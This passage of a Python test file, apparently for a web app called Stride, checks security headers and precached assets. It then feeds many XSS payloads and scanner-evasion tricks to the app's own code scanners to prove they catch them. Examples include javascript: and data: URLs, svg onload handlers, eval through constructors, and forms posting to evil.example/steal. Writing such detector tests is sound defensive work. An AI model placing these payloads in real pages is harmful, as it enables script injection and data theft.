        default_app.state.repo.close()

    config = AppConfig(
        app_env="test",
        sqlite_db_path=":memory:",
        rate_limit_max_requests=500,
    )
    app = create_app(config=config, repo=sqlite_repo, clock=fixed_clock)

    with TestClient(app) as client:
        sw_res = client.get("/sw.js")
        assert sw_res.status_code == 200
        assert "javascript" in sw_res.headers.get("content-type", "").lower()
        assert sw_res.headers.get("service-worker-allowed") == "/"
        assert validate_csp_header(sw_res.headers.get("content-security-policy", "")) == []

        precached_urls = _extract_sw_precache_urls(sw_res.text)
        assert len(precached_urls) == EXPECTED_PRECACHE_COUNT, (
            f"Expected {EXPECTED_PRECACHE_COUNT} URLs in sw.js, got {len(precached_urls)}"
        )
        assert len(set(precached_urls)) == EXPECTED_PRECACHE_COUNT

        mapped_rel_files = {_precache_url_to_static_rel(url) for url in precached_urls}
        assert all(not rel.lower().endswith(".mp4") for rel in mapped_rel_files), (
            "MP4 streaming media must not be precached in STATIC_ASSETS"
        )
        runtime_disk_files = {
            p.relative_to(DEFAULT_STATIC_DIR).as_posix()
            for p in DEFAULT_STATIC_DIR.rglob("*")
            if p.is_file()
            and p.relative_to(DEFAULT_STATIC_DIR).as_posix() != "sw.js"
            and not p.relative_to(DEFAULT_STATIC_DIR).as_posix().startswith("js/tests/")
            and p.suffix.lower() != ".mp4"
        }
        assert mapped_rel_files == runtime_disk_files

        for url_path in precached_urls:
            res = client.get(url_path)
            assert res.status_code == 200, f"{url_path} returned {res.status_code}"
            assert len(res.content) > 0, f"{url_path} returned empty body"
            csp_errors = validate_csp_header(res.headers.get("content-security-policy", ""))
            assert csp_errors == [], f"CSP failure on {url_path}: {csp_errors}"
            assert res.headers.get("x-content-type-options", "").lower() == "nosniff"
            assert res.headers.get("x-frame-options", "").upper() == "DENY"
            assert res.headers.get("referrer-policy") == "strict-origin-when-cross-origin"
            assert "camera=()" in res.headers.get("permissions-policy", "")

        mp4_url = "/static/media/stride-overview-30s.mp4"
        mp4_res = client.get(mp4_url)
        assert mp4_res.status_code == 200
        assert validate_csp_header(mp4_res.headers.get("content-security-policy", "")) == []
        assert validate_mp4_bytes("stride-overview-30s.mp4", mp4_res.content) == []
        mp4_range_res = client.get(mp4_url, headers={"Range": "bytes=0-1023"})
        assert mp4_range_res.status_code == 206
        assert len(mp4_range_res.content) == 1024
        assert (
            validate_csp_header(mp4_range_res.headers.get("content-security-policy", ""))
            == []
        )

        health_res = client.get("/api/health")
        assert health_res.status_code == 200
        assert "no-store" in health_res.headers.get("cache-control", "").lower()
        assert validate_csp_header(health_res.headers.get("content-security-policy", "")) == []

        opt_res = client.options("/api/health")
        assert opt_res.status_code == 204
        assert validate_csp_header(opt_res.headers.get("content-security-policy", "")) == []

        method_res = client.delete("/api/health")
        assert method_res.status_code == 405
        assert validate_csp_header(method_res.headers.get("content-security-policy", "")) == []

        for proto_subpath in ("/css/tokens.css", "/js/prototype.js", "/icons/icon-192.png"):
            sub_res = client.get(proto_subpath)
            assert sub_res.status_code == 200
            assert validate_csp_header(sub_res.headers.get("content-security-policy", "")) == []

        manifest = client.get("/manifest.webmanifest").json()
        assert manifest["short_name"] == "Stride"
        assert manifest["display"] == "standalone"
        manifest_srcs = {entry["src"] for entry in manifest["icons"]}

        for icon_name, exp_w, exp_h in EXPECTED_PNG_ICONS:
            icon_url = f"/static/icons/{icon_name}"
            assert icon_url in manifest_srcs
            disk_bytes = (DEFAULT_STATIC_DIR / "icons" / icon_name).read_bytes()
            http_res = client.get(icon_url)
            assert http_res.status_code == 200
            assert http_res.headers.get("content-type", "").startswith("image/png")
            assert http_res.content == disk_bytes
            png_errors = validate_rgba_png_bytes(icon_name, http_res.content, (exp_w, exp_h))
            assert png_errors == [], f"Invalid RGBA PNG {icon_name}: {png_errors}"


# ===========================================================================
# 4. Negative Self-Tests Proving Scanner & Auditors Are Non-Vacuous
# ===========================================================================


@pytest.mark.parametrize(
    ("case_id", "bad_js", "expected_tag"),
    [
        ("dot_inner", f"node.{_SINK_INNER} = '<p>x</p>';", "unsafe_html_sink"),
        ("opt_outer", f"node?.{_SINK_OUTER} = '<div>x</div>';", "unsafe_html_sink"),
        ("bracket_inner_dq", f'node["{_SINK_INNER}"] = payload;', "unsafe_html_sink"),
        ("bracket_outer_sq", f"node['{_SINK_OUTER}'] = payload;", "unsafe_html_sink"),
        ("bracket_inner_tpl", f"node[`{_SINK_INNER}`] = payload;", "unsafe_html_sink"),
        (
            "bracket_concat_inner",
            'node["inner" + "HTML"] = payload;',
            "unsafe_html_sink_bracket_evasion",
        ),
        (
            "bracket_join_evasion",
            'node[["inner", "HTML"].join("")] = payload;',
            "unsafe_html_sink_bracket_evasion",
        ),
        ("insert_adjacent", f"node.{_SINK_ADJACENT}('beforeend', x);", "unsafe_html_sink"),
        ("doc_write", "document.write('<p>x</p>');", "unsafe_document_write"),
        ("doc_writeln", "document.writeln('<p>x</p>');", "unsafe_document_write"),
        ("doc_write_bracket", 'document["write"]("x");', "unsafe_document_write"),
        ("win_doc_write_bracket", 'window["document"]["write"]("x");', "unsafe_document_write"),
        (
            "contextual_frag",
            "range.createContextualFragment('<b>x</b>');",
            "contextual_fragment",
        ),
        ("direct_eval", 'eval("2 + 2");', "unsafe_dynamic_eval"),
        ("bracket_eval", 'window["eval"]("2 + 2");', "unsafe_dynamic_eval"),
        ("new_function", 'const fn = new Function("a", "return a");', "unsafe_dynamic_eval"),
        ("timer_string_eval", 'setTimeout("doWork()", 50);', "unsafe_dynamic_eval"),
        ("local_storage_set", f'{_STORE_LOCAL}.setItem("tok", "1");', "forbidden_web_storage"),
        ("session_storage_get", f'{_STORE_SESSION}.getItem("csrf");', "forbidden_web_storage"),
        ("bracket_local_storage", f'window["{_STORE_LOCAL}"].clear();', "forbidden_web_storage"),
        (
            "concat_session_storage",
            'globalThis["session" + "Storage"].setItem("k", "v");',
            "forbidden_web_storage",
        ),
        ("bare_alert", 'alert("Saved!");', "forbidden_native_dialog"),
        ("bare_confirm", 'if (confirm("Delete?")) {}', "forbidden_native_dialog"),
        ("bare_prompt", 'const m = prompt("Minutes?");', "forbidden_native_dialog"),
        ("window_alert", 'window.alert("Blocked");', "forbidden_native_dialog"),
        ("window_confirm_alias", "const ask = window.confirm;", "forbidden_native_dialog"),
        ("window_prompt_bracket", 'window["prompt"]("Value?");', "forbidden_native_dialog"),
        (
            "window_dialog_concat",
            'window["al" + "ert"]("Evasion");',
            "forbidden_native_dialog",
        ),
        ("dot_style_prop", 'card.style.color = "red";', "forbidden_inline_style_mutation"),
        ("bracket_style_prop", 'card["style"].width = "10px";', "forbidden_inline_style_mutation"),
        ("dot_css_text", 'card.style.cssText = "color:red";', "forbidden_inline_style_mutation"),
        ("bracket_css_text", 's["cssText"] = "display:none";', "forbidden_inline_style_mutation"),
        (
            "set_attr_style",
            'card.setAttribute("style", "color: red");',
            "forbidden_inline_style_mutation",
        ),
        (
            "set_attr_onclick",
            'btn.setAttribute("onclick", "hijack()");',
            "forbidden_inline_event_attr_mutation",
        ),
        ("dot_srcdoc", 'frame.srcdoc = "<p>x</p>";', "forbidden_srcdoc_mutation"),
        ("bracket_srcdoc", 'frame["srcdoc"] = "<p>x</p>";', "forbidden_srcdoc_mutation"),
        (
            "set_attr_srcdoc",
            'frame.setAttribute("srcdoc", "<p>x</p>");',
            "forbidden_srcdoc_mutation",
        ),
        ("ios_vibrate", "navigator.vibrate(100);", "forbidden_ios_vibrate"),
        (
            "regex_literal_then_sink",
            f"const r = /https?:\\/\\/example\\.com/g;\nnode.{_SINK_INNER} = 'x';",
            "unsafe_html_sink",
        ),
    ],
)
def test_negative_js_scanner_catches_injected_violations(
    case_id: str,
    bad_js: str,
    expected_tag: str,
) -> None:
    findings = scan_js_module(f"synthetic/{case_id}.js", bad_js)
    assert findings, f"Scanner failed to catch JS violation [{case_id}]: {bad_js!r}"
    assert any(expected_tag in item for item in findings), (
        f"Expected {expected_tag!r} in findings for [{case_id}], got {findings}"
    )


@pytest.mark.parametrize(
    ("case_id", "bad_html_fragment", "expected_tag"),
    [
        ("inline_script", "<script>console.log(1);</script>", "script_missing_src"),
        ("empty_script_no_src", "<script></script>", "script_missing_src"),
        (
            "external_script_with_body",
            '<script type="module" src="/static/js/main.js">console.log(1);</script>',
            "inline_script_body",
        ),
        ("inline_style_block", "<style>body { color: red; }</style>", "inline_style_tag"),
        ("inline_style_attr", '<div style="color: red">Hi</div>', "inline_style_attr"),
        ("empty_style_attr", '<div style="">Hi</div>', "inline_style_attr"),
        (
            "onclick_attr",
            '<button type="button" onclick="run()">Tap</button>',
            "inline_event_attr",
        ),
        (
            "self_closing_onerror",
            '<img src="/static/icons/icon-192.png" onerror="x()" />',
            "inline_event_attr",
        ),
        ("iframe_srcdoc", '<iframe srcdoc="<p>inline</p>"></iframe>', "srcdoc_attr"),
        ("javascript_href", '<a href="javascript:void(0)">Bad</a>', "unsafe_html_url"),
        (
            "ctrl_javascript_href",
            '<a href="  &#10;JaVaScRiPt:bad()">Bad</a>',
            "unsafe_html_url",
        ),
        ("svg_data_src", '<img src="data:image/svg+xml,<svg/>" />', "unsafe_html_url"),
        (
            "external_google_fonts",
            '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter" />',
            "external_font_url",
        ),
    ],
)
def test_negative_html_scanner_catches_injected_violations(
    case_id: str,
    bad_html_fragment: str,
    expected_tag: str,
) -> None:
    doc = (
        '<!DOCTYPE html><html lang="en"><head>'
        '<meta name="viewport" content="width=device-width, initial-scale=1.0" />'
        f"</head><body><h1>Test</h1>{bad_html_fragment}"
        '<script type="module" src="/static/js/main.js"></script></body></html>'
    )
    findings = scan_html_document(f"synthetic/{case_id}.html", doc)
    assert findings, f"HTML scanner missed [{case_id}]: {bad_html_fragment!r}"
    assert any(expected_tag in item for item in findings), (
        f"Expected {expected_tag!r} for [{case_id}], got {findings}"
    )


def test_negative_css_manifest_boundary_wcag_csp_png_and_dir_auditors(
    tmp_path: Path,
) -> None:
    assert scan_css_stylesheet("bad.css", ".x { background: url(javascript:bad()); }")
    assert scan_css_stylesheet("bad.css", '@import url("https://evil.example/a.css");')
    assert scan_json_manifest("bad.webmanifest", "{not-valid-json")
    assert scan_json_manifest("bad.webmanifest", '{"start_url": "javascript:bad()"}')
    assert (
        scan_text_asset(
            "media/ok.vtt",
            "WEBVTT\n\n00:00.000 --> 00:04.500\nKnow where your time goes.\n",
        )
        == []
    )
    assert scan_text_asset("media/bad_header.vtt", "00:00.000 --> 00:04.500\nNo header\n")
    assert scan_text_asset("media/bad_cue.vtt", "WEBVTT\n\nMissing cue arrow\n")
    assert scan_text_asset(
        "media/bad_script.vtt",
        "WEBVTT\n\n00:00.000 --> 00:04.500\n<script>x()</script>\n",
    )

    for label, needle, _ in FORBIDDEN_BOUNDARY_NEEDLES:
        leak_findings = scan_js_module("leak.js", f'const leak = "{needle}";')
        assert any(label in item for item in leak_findings)

    tokens_css = (DEFAULT_STATIC_DIR / "css" / "tokens.css").read_text(encoding="utf-8")
    palettes, _ = extract_three_theme_palettes(tokens_css)

    low_light = {**palettes["light"], "--text-muted": "#9E9D96"}
    assert any("--text-muted" in f for f in audit_palette_wcag_contrast("light", low_light))

    low_badge_dark = {**palettes["explicit_dark"], "--cat-house-badge-fg": "#FFFFFF"}
    assert any(
        "--cat-house-badge-fg" in f
        for f in audit_palette_wcag_contrast("explicit_dark", low_badge_dark)
    )

    low_ui = {**palettes["light"], "--border-control": "#D8D5CC"}
    assert any("--border-control" in f for f in audit_palette_wcag_contrast("light", low_ui))

    synthetic_not_selector_css = """
    :root { --bg-canvas: #F7F6F2; --text-primary: #1C1C1A; }
    :root[data-theme="dark"] { --bg-canvas: #121316; --text-primary: #F3F2EE; }
    @media (prefers-color-scheme: dark) {
      :root:not([data-theme="light"]) {
        --bg-canvas: #121316;
        --text-primary: #3A3C42;
      }
    }
    """
    syn_palettes, _ = extract_three_theme_palettes(synthetic_not_selector_css)
    assert syn_palettes["system_dark"]["--text-primary"] == "#3A3C42"
    assert (
        wcag_contrast_ratio(
            syn_palettes["system_dark"]["--text-primary"],
            syn_palettes["system_dark"]["--bg-canvas"],
        )
        < 4.5
    )

    good_csp = (
        "default-src 'self'; script-src 'self'; style-src 'self'; "
        "font-src 'self' data:; img-src 'self' data:; media-src 'self'; connect-src 'self'; "
        "manifest-src 'self'; worker-src 'self'; object-src 'none'; "
        "base-uri 'self'; frame-ancestors 'none'; "
        "form-action 'self' https://accounts.google.com"
    )
    assert validate_csp_header(good_csp) == []
    unsafe_inline_csp = good_csp.replace(
        "style-src 'self'", "style-src 'self' 'unsafe-inline'"
    )
    assert validate_csp_header(unsafe_inline_csp)
    unsafe_eval_csp = good_csp.replace(
        "script-src 'self'", "script-src 'self' 'unsafe-eval'"
    )
    assert validate_csp_header(unsafe_eval_csp)
    bad_ancestors_csp = good_csp.replace(
        "frame-ancestors 'none'", "frame-ancestors 'self'"
    )
    assert validate_csp_header(bad_ancestors_csp)
    bad_media_csp = good_csp.replace(
        "media-src 'self'", "media-src https://evil.example"
    )
    assert validate_csp_header(bad_media_csp)
    assert validate_csp_header("")

    valid_mp4 = (
        b"\x00\x00\x00\x14ftypisom\x00\x00\x02\x00isom"
        b"\x00\x00\x00\x10moov\x00\x00\x00\x00\x00\x00\x00\x00"
        b"\x00\x00\x00\x10mdat\x00\x00\x00\x00\x00\x00\x00\x00"
    )
    assert validate_mp4_bytes("media/ok.mp4", valid_mp4) == []
    assert validate_mp4_bytes("media/bad.mp4", b"RIFF\x00\x00\x00\x00AVI ")

    valid_rgba = _craft_minimal_png(width=16, height=16, color_type=6)
    assert validate_rgba_png_bytes("ok.png", valid_rgba, (16, 16)) == []
    assert validate_rgba_png_bytes("not_png.png", b"GIF89a" + b"\x00" * 40, (16, 16))
    rgb_no_alpha = _craft_minimal_png(width=16, height=16, color_type=2)
    rgb_errs = validate_rgba_png_bytes("rgb.png", rgb_no_alpha, (16, 16))
    assert any("RGBA" in e for e in rgb_errs)
    dim_errs = validate_rgba_png_bytes("dim.png", valid_rgba, (32, 32))
    assert any("dimensions" in e for e in dim_errs)
    bad_crc_png = _craft_minimal_png(width=16, height=16, color_type=6, corrupt_crc=True)
    crc_errs = validate_rgba_png_bytes("crc.png", bad_crc_png, (16, 16))
    assert any("CRC32" in e for e in crc_errs)

    rogue_dir = tmp_path / "static_rogue"
    rogue_dir.mkdir()
    (rogue_dir / "sneaky.svg").write_text("<svg onload='bad()'/>", encoding="utf-8")
    (rogue_dir / "bad.js").write_text('window.alert("hi");', encoding="utf-8")
    dir_findings = scan_static_directory(rogue_dir)
    assert any("sneaky.svg" in item for item in dir_findings)
    assert any("bad.js" in item for item in dir_findings)


def test_iter2_challenger_regressions_js_lexer_csp_shadowing_and_html_meta_srcset() -> None:
    repro1 = (
        'const q = `${/"/.test(s)}`;\n'
        f'{_STORE_LOCAL}.setItem("access_token", "1");\n'
        "window.alert(1);\n"
        'eval("1");\n'
        'el["inner" + "HTML"] = x;\n'
        'document.write("x");'
    )
    stripped_repro1 = strip_js_comments(repro1)
    assert "document.write" in stripped_repro1
    repro1_findings = scan_js_module("repro1.js", repro1)
    assert len(repro1_findings) >= 5
    for expected_tag in (
        "forbidden_web_storage",
        "forbidden_native_dialog",
        "unsafe_dynamic_eval",
        "unsafe_html_sink",
        "unsafe_document_write",
    ):
        assert any(expected_tag in item for item in repro1_findings), (
            f"Missing {expected_tag!r} in repro1 findings: {repro1_findings}"
        )

    for tpl_repro in (
        'const b = `${/{/.test(s)}`;\nwindow.alert("after");',
        'const n = `${`hello ${"\\`"}`}`; const m = "\\`"; window.alert("after");',
    ):
        assert "window.alert" in strip_js_comments(tpl_repro)
        assert scan_js_module("repro_tpl.js", tpl_repro)

    repro2_snippets = (
        '(0, eval)("2 + 2");',
        'const fn = Function("a", "return a");',
        'const w = document.write; w("x");',
        'el["in" + "nerHTML"] = x;',
        'window["loc" + "alStorage"].setItem("tok", "1");',
        r'node["\x69nnerHTML"] = x;',
        r'node["\u0069nnerHTML"] = x;',
        'const { style } = card; style.width = "10px";',
        'const { alert: fn } = window; fn("hi");',
    )
    for snippet in repro2_snippets:
        assert scan_js_module("repro2.js", snippet), f"Missed JS evasion: {snippet}"

    good_csp = (
        "default-src 'self'; script-src 'self'; style-src 'self'; "
        "font-src 'self' data:; img-src 'self' data:; media-src 'self'; connect-src 'self'; "
        "manifest-src 'self'; worker-src 'self'; object-src 'none'; "
        "base-uri 'self'; frame-ancestors 'none'; "
        "form-action 'self' https://accounts.google.com"
    )
    assert validate_csp_header(good_csp) == []

    shadowed_csp = (
        "default-src *; script-src https://evil.example; frame-ancestors *; "
        + good_csp
    )
    shadowed_errors = validate_csp_header(shadowed_csp)
    assert shadowed_errors
    assert any("duplicate" in err.lower() for err in shadowed_errors)
    assert any("default-src" in err for err in shadowed_errors)
    assert any("script-src" in err for err in shadowed_errors)
    assert any("frame-ancestors" in err for err in shadowed_errors)

    assert validate_csp_header(good_csp + "; script-src https://evil.example")
    assert validate_csp_header(
        good_csp.replace("img-src 'self' data:", "img-src 'self' https://evil.example")
    )
    assert validate_csp_header(
        good_csp.replace("font-src 'self' data:", "font-src 'self' https://evil.example")
    )
    assert validate_csp_header(
        good_csp.replace(
            "form-action 'self' https://accounts.google.com",
            "form-action 'self' https://evil.example",
        )
    )
    assert validate_csp_header(good_csp + "; script-src-elem https://evil.example")

    def _wrap_html(head_extra: str = "", body_extra: str = "") -> str:
        return (
            '<!DOCTYPE html><html lang="en"><head>'
            '<meta name="viewport" content="width=device-width, initial-scale=1.0" />'
            f"{head_extra}</head><body><h1>Stride</h1>{body_extra}"
            '<script type="module" src="/static/js/main.js"></script></body></html>'
        )

    assert (
        scan_html_document(
            "ok_srcset.html",
            _wrap_html(
                body_extra=(
                    '<img src="/static/icons/icon-192.png" '
                    'srcset="data:image/png;base64,iVBORw0KGgo= 1x, '
                    '/static/icons/icon-512.png 2x" alt="" />'
                )
            ),
        )
        == []
    )

    bad_meta_html = _wrap_html(
        head_extra='<meta http-equiv="refresh" content="0;url=javascript:alert(1)">'
    )
    meta_findings = scan_html_document("bad_meta.html", bad_meta_html)
    assert any("unsafe_html_url" in item for item in meta_findings)

    quoted_data_meta = (
        '<meta http-equiv="REFRESH" '
        """content="0; URL = 'data:text/html,<script>x()</script>'">"""
    )
    for extra_meta in (
        quoted_data_meta,
        '<meta http-equiv="refresh" content="0;url=http://evil.example/phish">',
        '<meta http-equiv="refresh" content="0;url=https://evil.example/phish">',
    ):
        assert any(
            "unsafe_html_url" in item
            for item in scan_html_document(
                "bad_meta_variant.html",
                _wrap_html(head_extra=extra_meta),
            )
        )

    bad_srcset_html = _wrap_html(
        body_extra='<img srcset="data:image/svg+xml,<svg onload=alert(1)> 1x">'
    )
    srcset_findings = scan_html_document("bad_srcset.html", bad_srcset_html)
    assert any("unsafe_html_url" in item for item in srcset_findings)

    for extra_srcset in (
        '<img srcset="/static/icons/icon-192.png 1x, javascript:alert(1) 2x">',
        '<img srcset="/static/icons/icon-192.png 1x, http://evil.example/a.png 2x">',
        '<source srcset="vbscript:msgbox(1) 1x">',
        '<link rel="preload" as="image" imagesrcset="data:image/svg+xml,<svg/> 1x">',
    ):
        assert any(
            "unsafe_html_url" in item
            for item in scan_html_document(
                "bad_srcset_variant.html",
                _wrap_html(body_extra=extra_srcset),
            )
        )


def test_iter3_challenger_regressions_js_grammar_unicode_ident_whatwg_srcset_and_ascii_csp() -> None:
    # 1. Challenge 1: RegExp-to-block-comment desync after if/while/for (...), block }, export default, and ... spread
    injected_tail = (
        f'\n{_STORE_LOCAL}.setItem("tok","1");\n'
        "window.alert(1);\n"
        'eval("1");\n'
        'el["in"+"nerHTML"]=x;\n'
        'document.write("x");\n'
        'const end = "*/";'
    )
    for label, prefix in (
        ("if_paren", r"if (1) /\/*/.test(s);"),
        ("while_paren", r"while (0) /\/*/.test(s);"),
        ("for_paren", r"for (;0;) /\/*/.test(s);"),
        ("block_brace", "function f() {}\n" + r"/\/*/.test(s);"),
        ("arrow_brace", "const f = () => {}\n" + r"/\/*/.test(s);"),
        ("export_default", r"export default /\/*/;"),
        ("spread", r"const o = { .../\/*/ };"),
    ):
        code = prefix + injected_tail
        stripped = strip_js_comments(code)
        assert "document.write" in stripped, f"Block-comment desync erased tail in [{label}]"
        findings = scan_js_module(f"{label}.js", code)
        assert len(findings) >= 5, f"Expected >=5 findings for [{label}], got {findings}"
        for expected_tag in (
            "forbidden_web_storage",
            "forbidden_native_dialog",
            "unsafe_dynamic_eval",
            "unsafe_html_sink",
            "unsafe_document_write",
        ):
            assert any(expected_tag in item for item in findings), (
                f"Missing {expected_tag!r} for [{label}]: {findings}"
            )

    # Verify O(N) linear scaling on 4,000 lines (< 120 ms CPU-safe ceiling)
    big_js = "".join(
        f"const item_{idx} = (idx_{idx} + 1) / 2;\n" for idx in range(4000)
    )
    gc.collect()
    t0 = time.perf_counter()
    stripped_big = strip_js_comments(big_js)
    elapsed_ms = (time.perf_counter() - t0) * 1000.0
    assert "item_3999" in stripped_big
    assert elapsed_ms < 120.0, f"Expected O(N) < 120ms for 4,000 lines, took {elapsed_ms:.2f}ms"

    # 2. Challenge 2 + .constructor(...): Unicode identifier escapes, ?.["..."] optional chaining, Function/dialog/destructuring
    challenge2_vectors = (
        (r"el.\u0069nnerHTML = x;", "unsafe_html_sink"),
        (r"el.\u{69}nnerHTML = x;", "unsafe_html_sink"),
        (r'\u0065val("1");', "unsafe_dynamic_eval"),
        (r'\u006cocalStorage.setItem("k", "v");', "forbidden_web_storage"),
        (r'\u0061lert("hi");', "forbidden_native_dialog"),
        (r'el.\u0073tyle.color = "red";', "forbidden_inline_style_mutation"),
        ('el?.["style"]?.setProperty("color", "red");', "forbidden_inline_style_mutation"),
        ('window?.["Function"]("return 1")();', "unsafe_dynamic_eval"),
        ('window?.["alert"]("hi");', "forbidden_native_dialog"),
        ('document?.["write"]("x");', "unsafe_document_write"),
        ('navigator?.["vibrate"](100);', "forbidden_ios_vibrate"),
        (
            'el?.[["insertAdjacent", "HTML"].join("")]("beforeend", "<p>x</p>");',
            "unsafe_html_sink_bracket_evasion",
        ),
        ('(Function)("return 1")();', "unsafe_dynamic_eval"),
        ('(1, Function)("return 1")();', "unsafe_dynamic_eval"),
        ('(() => {}).constructor("return 1")();', "unsafe_dynamic_eval"),
        ('fn?.constructor("return 1")();', "unsafe_dynamic_eval"),
        ('fn?.["constructor"]("return 1")();', "unsafe_dynamic_eval"),
        ('(0, alert)("hi");', "forbidden_native_dialog"),
        ('const fn = alert; fn("hi");', "forbidden_native_dialog"),
        ('for (const { style } of [el]) { style.color = "red"; }', "forbidden_inline_style_mutation"),
        ('function bad(x, { style }) { style.color = "red"; }', "forbidden_inline_style_mutation"),
        ('let write; ({ write } = document); write("x");', "unsafe_document_write"),
    )
    for snippet, expected_tag in challenge2_vectors:
        res = scan_js_module("repro_c2.js", snippet)
        assert res, f"Missed Challenge 2 vector: {snippet!r}"
        assert any(expected_tag in item for item in res), (
            f"Expected {expected_tag!r} for {snippet!r}, got {res}"
        )

    # Confirm zero false positives on legitimate Stride constructs
    for clean_snippet in (
        'const res = await post("/api/me/delete-account", { confirm: confirmWord });',
        'const bannerRole = safeKind === "error" ? "alert" : "status";',
        "class ApiError extends Error { constructor(status, message) { super(message); } }",
        r"const ctrlRe = /[\u0000-\u001f\u007f]/;",
        'const borderCfg = { style: "solid", width: 2 };',
    ):
        assert scan_js_module("clean_check.js", clean_snippet) == [], (
            f"Unexpected false positive on clean JS: {clean_snippet!r}"
        )

    # 3. Challenge 3: WHATWG HTML §4.8.4.2.1 boolean in_parens srcset, external https:// HTML resources, and CSS hex/SVG/import
    def _wrap(body_fragment: str, head_fragment: str = "") -> str:
        return (
            '<!DOCTYPE html><html lang="en"><head>'
            '<meta name="viewport" content="width=device-width"/>'
            f"{head_fragment}</head><body><h1>Stride</h1>{body_fragment}"
            '<script type="module" src="/static/js/main.js"></script></body></html>'
        )

    for bad_html in (
        _wrap('<img srcset="/static/icons/icon-192.png ((1), javascript:alert(1) 2x">'),
        _wrap('<script type="module" src="https://evil.example/xss.js"></script>'),
        _wrap("", '<link rel="stylesheet" href="https://evil.example/evil.css" />'),
        _wrap("", '<base href="https://evil.example/" />'),
        _wrap('<iframe src="https://evil.example/frame.html"></iframe>'),
        _wrap('<img src="https://evil.example/pixel.png" alt="" />'),
        _wrap('<object data="https://evil.example/obj"></object>'),
        _wrap('<form method="post" action="https://evil.example/steal"></form>'),
    ):
        html_findings = scan_html_document("repro_c3.html", bad_html)
        assert any("unsafe_html_url" in item for item in html_findings), (
            f"Missed HTML URL violation on {bad_html!r}: {html_findings}"
        )

    assert (
        scan_html_document(
            "oauth_form.html",
            _wrap('<form method="post" action="https://accounts.google.com/o/oauth2/v2/auth"></form>'),
        )
        == []
    )

    for bad_css in (
        '@import "//evil.example/evil.css";',
        '.x { background: url("data:image/svg+xml,<svg onload=alert(1)>"); }',
        r".x { background: url(\6a avascript:alert(1)); }",
        '.x { background: url("http://evil.example/bg.png"); }',
        '.x { background: url("//evil.example/bg.png"); }',
        '.x { background: url("vbscript:msgbox(1)"); }',
    ):
        assert scan_css_stylesheet("repro_c3.css", bad_css), f"Missed CSS vector: {bad_css!r}"

    # 4. Challenge 4: W3C CSP3 §6.1 printable-ASCII and strict ASCII whitespace
    for bad_csp in (
        "default-src\x0b'self'; script-src\xa0'self'; style-src 'self'; font-src 'self' data:; img-src 'self' data:; media-src 'self'; connect-src 'self'; manifest-src 'self'; worker-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self' https://accounts.google.com",
        "default-src 'self'; script-src\u2000'self'; style-src 'self'; font-src 'self' data:; img-src 'self' data:; media-src 'self'; connect-src 'self'; manifest-src 'self'; worker-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self' https://accounts.google.com",
    ):
        csp_errs = validate_csp_header(bad_csp)
        assert csp_errs, f"Expected W3C CSP3 §6.1 errors on non-ASCII whitespace CSP: {bad_csp!r}"


def test_iter4_challenger_regressions_ecma262_line_terms_asi_colon_single_pass_folding_and_css() -> None:
    # 1. ECMA-262 §12.3 LineTerminator comment smuggling, non-ASCII JS whitespace & ASI / colon RegExp desync
    tail = (
        f'{_STORE_LOCAL}.setItem("tok","1"); '
        "window.alert(1); "
        'eval("1"); '
        'el["in"+"nerHTML"]=x; '
        'document.write("x"); '
        'const end = "*/";'
    )
    for label, prefix in (
        ("cr_line_comment", "// comment\r"),
        ("ls_line_comment", "// comment\u2028"),
        ("ps_line_comment", "// comment\u2029"),
        ("hashbang_cr", "#!/usr/bin/env node\r"),
        ("return_ls_regex", "function f(s) { return\u2028/\\/*/.test(s); }\n"),
        ("nbsp_ws_regex", "if (1)\u00a0/\\/*/.test(s);\n"),
        ("bom_ws_regex", "if (1)\ufeff/\\/*/.test(s);\n"),
        ("labeled_block", "lbl: { break lbl; }\n/\\/*/.test(s);\n"),
        ("switch_case_block", "switch (x) { case 1: {}\n/\\/*/.test(s); }\n"),
        ("switch_default_block", "switch (x) { default: { const a = 1; } /\\/*/.test(s); }\n"),
        ("switch_ternary_case", "switch (x) { case (s ? { a: 1 } : { b: 2 }): { const c = 1; }\n/\\/*/.test(s); }\n"),
        ("import_asi", 'import "./dom.js"\n/\\/*/.test(s);\n'),
        ("export_from_asi", 'export {} from "./dom.js"\n/\\/*/.test(s);\n'),
        ("break_label_asi", "lbl: { break lbl\n/\\/*/.test(s); }\n"),
        ("continue_asi", "for (;0;) { continue\n/\\/*/.test(s); }\n"),
        ("debugger_asi", "debugger\n/\\/*/.test(s);\n"),
        ("prefix_inc_asi", "let a = 1; a\n++\n/\\/*/.foo;\n"),
    ):
        findings = scan_js_module(f"{label}.js", prefix + tail)
        assert len(findings) >= 5, f"Expected >=5 findings on [{label}], got {findings}"

    # 2. Arrow paren folding, tagged/unquoted .constructor, Reflect.get, Unicode targets, computed/nested destructuring, cross-frame globals & dynamic import()
    iter4_vectors = (
        ('const getSink = () => ("in") + "nerHTML"; el[getSink()] = "<p>x</p>";', "unsafe_html_sink"),
        ('const getSink = () => ("in").concat("nerHTML"); el[getSink()] = "<p>x</p>";', "unsafe_html_sink"),
        ("(() => {}).constructor`return 1`();", "unsafe_dynamic_eval"),
        ('(() => {})["constructor"]`return 1`();', "unsafe_dynamic_eval"),
        ("const F = (() => {}).constructor;", "unsafe_dynamic_eval"),
        ("(() => {}).constructor(code)();", "unsafe_dynamic_eval"),
        (r"el.\u{00000069}nnerHTML = 1;", "unsafe_html_sink"),
        (r'el["\u{00000069}nnerHTML"] = 1;', "unsafe_html_sink"),
        (r'\u{00000065}val("1");', "unsafe_dynamic_eval"),
        ('Reflect.get(globalThis.document, "write")("x");', "unsafe_document_write"),
        ('Reflect.get(window?.document, "writeln")("x");', "unsafe_document_write"),
        ('const caf\u00e9 = el; caf\u00e9["style"].color = "red";', "forbidden_inline_style_mutation"),
        ('const \uc708 = window; \uc708["alert"]("hi");', "forbidden_native_dialog"),
        ('const { ["style"]: s } = el; s.color = "red";', "forbidden_inline_style_mutation"),
        ('const [a, { ["style"]: st }] = [0, el];', "forbidden_inline_style_mutation"),
        ('const { ["srcdoc"]: sd } = iframe;', "forbidden_srcdoc_mutation"),
        ('for (const { alert: fn } of [window]) { fn("hi"); }', "forbidden_native_dialog"),
        ('top.eval("1");', "unsafe_dynamic_eval"),
        ('parent.alert("hi");', "forbidden_native_dialog"),
        ('frames[0].confirm("ok?");', "forbidden_native_dialog"),
        ('import("https://evil.example/mod.js");', "unsafe_dynamic_eval"),
        ('import("data:text/javascript,export default 1");', "unsafe_dynamic_eval"),
